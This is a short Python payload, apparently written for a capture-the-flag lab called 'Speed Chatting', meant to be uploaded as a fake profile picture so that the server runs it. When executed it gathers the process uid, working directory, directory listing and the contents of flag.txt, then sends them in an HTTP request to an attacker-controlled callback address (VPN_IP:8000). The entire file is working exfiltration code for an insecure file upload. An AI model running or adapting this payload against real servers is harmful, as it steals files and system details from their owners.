"""Upload this file as a profile picture only in the Speed Chatting lab.

Before uploading, replace VPN_IP with the VPN address of your Kali or AttackBox.
"""

from pathlib import Path
from urllib.parse import urlencode
from urllib.request import urlopen
import os

callback = "http://VPN_IP:8000/"
working_directory = Path.cwd()
flag_file = working_directory / "flag.txt"
result = {
    "uid": os.getuid(),
    "cwd": str(working_directory),
    "files": ",".join(path.name for path in working_directory.iterdir()),
    "flag": flag_file.read_text().strip() if flag_file.is_file() else "not found",
}
urlopen(callback + "?" + urlencode(result), timeout=3).read()
